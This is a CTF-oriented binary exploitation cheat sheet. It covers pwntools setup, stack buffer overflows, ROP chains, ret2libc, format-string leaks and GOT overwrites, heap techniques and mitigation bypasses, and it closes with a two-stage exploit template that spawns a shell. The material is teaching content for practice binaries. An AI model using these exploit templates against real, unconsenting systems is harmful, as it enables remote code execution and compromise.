# 💥 Binary Exploitation (Pwn)

> **Goal:** Exploit memory vulnerabilities in compiled binaries to gain code execution, read memory, or escalate privileges.

---

## Table of Contents
1. [Setup & Pwntools](#1-setup--pwntools)
2. [Stack Buffer Overflow](#2-stack-buffer-overflow)
3. [Return-Oriented Programming (ROP)](#3-return-oriented-programming-rop)
4. [ret2libc](#4-ret2libc)
5. [Format String Vulnerability](#5-format-string-vulnerability)
6. [Heap Exploitation](#6-heap-exploitation)
7. [Security Mitigations & Bypasses](#7-security-mitigations--bypasses)
8. [Quick Exploit Template](#8-quick-exploit-template)

---

## 1. Setup & Pwntools

```bash
pip install pwntools
sudo apt install gdb pwndbg gcc python3

# Check binary protections first
checksec ./binary
```

### checksec Output Explained
```
Arch:     amd64-64-little     → 64-bit x86
RELRO:    Partial             → GOT partially writable
Stack:    No canary found     → no stack cookie ✓ (exploitable)
NX:       NX enabled          → stack not executable (need ROP)
PIE:      No PIE              → fixed addresses ✓ (easier)
```

### pwntools Quick Start
```python
from pwn import *

# Context
context.arch = 'amd64'   # or 'i386'
context.os = 'linux'
context.log_level = 'debug'  # verbose output

# Connect
p = process('./binary')                         # local
p = remote('challenge.ctf.com', 1337)           # remote

# I/O
p.sendline(b'input')
p.send(b'no newline')
p.sendlineafter(b'prompt:', b'input')
p.sendafter(b'prompt:', b'input')

response = p.recvline()
response = p.recv(64)
response = p.recvuntil(b'marker')
response = p.recvall()

# Helper
p.interactive()   # get interactive shell

# Packing
p64(0xdeadbeef)   # little-endian 8 bytes
p32(0xdeadbeef)   # little-endian 4 bytes
u64(b'\xef\xbe\xad\xde\x00\x00\x00\x00')  # unpack
```

---

## 2. Stack Buffer Overflow

### What It Is
Writing beyond a buffer's bounds on the stack — overwrite saved return address to control EIP/RIP.

### Step-by-Step: Basic Buffer Overflow

**Step 1 — Confirm the overflow**
```python
python3 -c "print('A' * 200)" | ./binary
# Segfault or crash → potential overflow
```

**Step 2 — Find the offset to return address**
```bash
# Method A: cyclic pattern
python3 -c "from pwn import *; print(cyclic(200).decode())" | ./binary
# Read SIGSEGV address from crash → find offset:
python3 -c "from pwn import *; print(cyclic_find(0x61616175))"   # use crash address

# Method B: in GDB
gdb ./binary
run <<< $(python3 -c "from pwn import *; sys.stdout.buffer.write(cyclic(200))")
# After crash: info registers → read rsp/rip
# x/wx $rsp → read value at stack pointer
python3 -c "from pwn import *; print(cyclic_find(0x61617661))"
```

**Step 3 — Control return address**
```python
from pwn import *
p = process('./binary')

offset = 72  # bytes to reach return address
ret_addr = p64(0x401234)  # address to jump to (e.g., win function)

payload = b'A' * offset + ret_addr
p.sendline(payload)
p.interactive()
```

**Step 4 — Find win function address**
```bash
# If binary has a "win" or "get_shell" function:
nm binary | grep win
objdump -d binary | grep -i "win\|shell\|flag"
readelf -s binary | grep win

# In GDB:
info functions
print win
```

### 32-bit vs 64-bit Calling Conventions

| | 32-bit | 64-bit |
|---|---|---|
| Args | Stack | RDI, RSI, RDX, RCX, R8, R9 |
| Return | EAX | RAX |
| Addr size | 4 bytes (p32) | 8 bytes (p64) |

---

## 3. Return-Oriented Programming (ROP)

### What It Is
When NX is enabled (stack not executable), chain small "gadgets" (instructions ending in `ret`) to build arbitrary code execution.

### Find Gadgets
```bash
# ROPgadget
ROPgadget --binary ./binary --rop
ROPgadget --binary ./binary | grep "pop rdi"
ROPgadget --binary ./binary | grep ": ret$"

# ropper
ropper -f ./binary --search "pop rdi"

# pwntools
from pwn import *
elf = ELF('./binary')
rop = ROP(elf)
rop.find_gadget(['pop rdi', 'ret'])
```

### Step-by-Step: ROP Chain

**Step 1 — Find gadgets you need**
```bash
ROPgadget --binary ./binary | grep "pop rdi ; ret"
ROPgadget --binary ./binary | grep "pop rsi ; ret"
ROPgadget --binary ./binary | grep ": ret$"   # alignment gadget
```

**Step 2 — Build the chain**
```python
from pwn import *

elf = ELF('./binary')
rop = ROP(elf)

# Example: call puts(puts_got) to leak libc address
pop_rdi = p64(0x401234)   # gadget address
puts_got = p64(elf.got['puts'])
puts_plt = p64(elf.plt['puts'])
main = p64(elf.sym['main'])

payload = b'A' * offset
payload += pop_rdi
payload += puts_got
payload += puts_plt
payload += main     # return to main after leak to do second stage

p.sendline(payload)
```

**Step 3 — pwntools ROP (automated)**
```python
from pwn import *
elf = ELF('./binary')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
rop = ROP(elf)

# Automatically find and use gadgets
rop.puts(elf.got['puts'])
rop.main()

payload = flat({offset: rop.chain()})
p.sendline(payload)
```

---

## 4. ret2libc

### What It Is
No shell function in binary → leak libc base address, calculate `system()` and `/bin/sh` addresses, call `system("/bin/sh")`.

### Step-by-Step

**Step 1 — Leak a libc address**
```python
# Use puts() to print a GOT entry (contains real libc address)
payload = b'A' * offset
payload += p64(pop_rdi_gadget)
payload += p64(elf.got['puts'])     # arg: address to print
payload += p64(elf.plt['puts'])     # call puts
payload += p64(elf.sym['main'])     # loop back

p.sendline(payload)
p.recvuntil(b'\n')  # skip other output
leak = u64(p.recvline().strip().ljust(8, b'\x00'))
log.info(f"Puts @ {hex(leak)}")
```

**Step 2 — Calculate libc base**
```python
# Find puts offset in libc
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
# Or: ldd ./binary → find libc path

libc_base = leak - libc.sym['puts']
log.info(f"libc base @ {hex(libc_base)}")

system = libc_base + libc.sym['system']
bin_sh = libc_base + next(libc.search(b'/bin/sh\x00'))
```

**Step 3 — Call system("/bin/sh")**
```python
# Need ret gadget for stack alignment (16-byte alignment required in 64-bit)
ret_gadget = p64(0x401016)   # find with: ROPgadget --binary ./binary | grep ": ret$"

payload = b'A' * offset
payload += ret_gadget         # stack alignment
payload += p64(pop_rdi_gadget)
payload += p64(bin_sh)
payload += p64(system)

p.sendline(payload)
p.interactive()   # shell!
```

### libc Identification
```bash
# When you only have the leak value and binary, find libc version:
# https://libc.blukat.me/     (input symbol + last 3 nibbles of address)
# https://libc.rip/           (same)

# Last 12 bits of address don't change (page-aligned)
# e.g., puts leak = 0x7f...d6a0 → search d6a0 for puts
```

---

## 5. Format String Vulnerability

### What It Is
`printf(user_input)` instead of `printf("%s", user_input)` — attacker controls format string.

### Detection
```
Input: %p.%p.%p.%p
Output: 0x7fff...0x40...  → vulnerable!
```

### Read Arbitrary Memory
```
%N$p   → print Nth stack value as pointer
%N$s   → print Nth stack value as string

# Find offset where your input appears on stack:
AAAA.%1$p.%2$p.%3$p...%20$p
# Look for 0x41414141 (AAAA) → that's your offset N
```

### Step-by-Step: Leak Stack Canary / Addresses
```python
from pwn import *
p = process('./binary')

# Find where input appears in stack (test locally)
p.sendline(b'AAAA.' + b'.'.join([f'%{i}$p'.encode() for i in range(1,30)]))
output = p.recvline()
# Find index where 0x41414141 appears

# Leak specific values
p.sendline(b'%7$p')   # leak 7th stack value
```

### Write to Arbitrary Address (GOT overwrite)
```python
from pwn import *
p = process('./binary')

# pwntools fmtstr_payload handles this automatically
payload = fmtstr_payload(
    offset,                # offset where your input appears
    {elf.got['exit']: elf.sym['win']}  # GOT entry → overwrite with win()
)
p.sendline(payload)
```

### 🔗 References
- https://ir0nstone.gitbook.io/notes/types/stack/format-string
- https://exploit.education/

---

## 6. Heap Exploitation

### Basics
```
Heap chunks have headers: size, prev_size, flags
malloc() → returns chunk
free() → puts chunk on freelist (bins)
```

### Common Vulnerabilities

**Use After Free (UAF)**
```c
char *ptr = malloc(64);
free(ptr);
// ptr still points to freed memory
// Allocate again → same chunk, read/write old data
```

**Heap Overflow**
```c
// Write beyond chunk boundary → corrupt next chunk's metadata
```

**Double Free**
```c
free(ptr);
free(ptr);  // corrupts freelist
```

### tcache Poisoning (glibc 2.27+)
```python
# 1. Allocate chunk A
# 2. Free chunk A (goes to tcache)
# 3. Overwrite chunk A's fd pointer (next pointer) with target address
# 4. Allocate twice → second allocation returns target address
# 5. Write to that allocation → arbitrary write
```

### Tools
```bash
# heap visualization in GDB
pwndbg: heap, bins, chunks, vis_heap_chunks
gef: heap bins, heap chunks

# pwntools heap helpers
from pwn import *
# Use gdb.attach(p) to inspect heap state
```

### 🔗 References
- https://ir0nstone.gitbook.io/notes/types/heap
- https://heap-exploitation.dhavalkapil.com/
- https://github.com/shellphish/how2heap

---

## 7. Security Mitigations & Bypasses

| Mitigation | What It Does | Bypass |
|-----------|--------------|--------|
| **NX / DEP** | Stack not executable | ROP chains |
| **ASLR** | Randomize addresses at load | Leak an address, calculate offsets |
| **PIE** | Randomize binary base | Leak binary address (same method) |
| **Stack Canary** | Random value before ret addr | Leak canary via format string or brute force |
| **RELRO Full** | GOT read-only | Use __malloc_hook, __free_hook, etc. |

### Canary Leak (Format String)
```python
# Canary is at a fixed stack offset (find in GDB: info frame)
# Usually ends in \x00 byte
p.sendline(b'%15$p')   # try offsets 15-25 until you see canary pattern
canary = int(p.recvline(), 16)

payload = b'A' * offset_to_canary
payload += p64(canary)    # restore canary
payload += b'B' * 8      # overwrite saved rbp
payload += p64(win_addr)  # return address
```

### PIE Bypass (Leak + Calculate)
```python
# Leak any address in the binary (format string, puts, etc.)
# Calculate base: leaked_addr - known_offset_in_binary
binary_base = leaked_main_addr - elf.sym['main']
win = binary_base + elf.sym['win']
```

---

## 8. Quick Exploit Template

```python
#!/usr/bin/env python3
from pwn import *

# ─── CONFIG ───────────────────────────────────────────────────
context.arch = 'amd64'
context.log_level = 'info'

LOCAL = True
BINARY = './vuln'
REMOTE_HOST = 'challenge.ctf.com'
REMOTE_PORT = 1337

elf = ELF(BINARY)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')  # adjust as needed

# ─── CONNECT ──────────────────────────────────────────────────
if LOCAL:
    p = process(BINARY)
    # gdb.attach(p, 'break main')  # uncomment to debug
else:
    p = remote(REMOTE_HOST, REMOTE_PORT)

# ─── STAGE 1: LEAK ────────────────────────────────────────────
offset = 72  # bytes to return address

pop_rdi = p64(0xdeadbeef)   # ROPgadget --binary ./vuln | grep "pop rdi"
ret     = p64(0xdeadbeef)   # for stack alignment

payload1 = flat(
    b'A' * offset,
    pop_rdi,
    elf.got['puts'],
    elf.plt['puts'],
    elf.sym['main'],
)

p.sendlineafter(b'input: ', payload1)
leak = u64(p.recvline().strip().ljust(8, b'\x00'))
libc_base = leak - libc.sym['puts']
log.success(f"libc base: {hex(libc_base)}")

system  = libc_base + libc.sym['system']
bin_sh  = libc_base + next(libc.search(b'/bin/sh\x00'))

# ─── STAGE 2: SHELL ───────────────────────────────────────────
payload2 = flat(
    b'A' * offset,
    ret,          # alignment
    pop_rdi,
    p64(bin_sh),
    p64(system),
)

p.sendlineafter(b'input: ', payload2)
p.interactive()
```

### 🔗 References
- https://ir0nstone.gitbook.io/notes/ ← **best pwn guide for CTF**
- https://github.com/pwndbg/pwndbg
- https://ropemporium.com/ (ROP challenges)
- https://exploit.education/
- https://pwn.college/
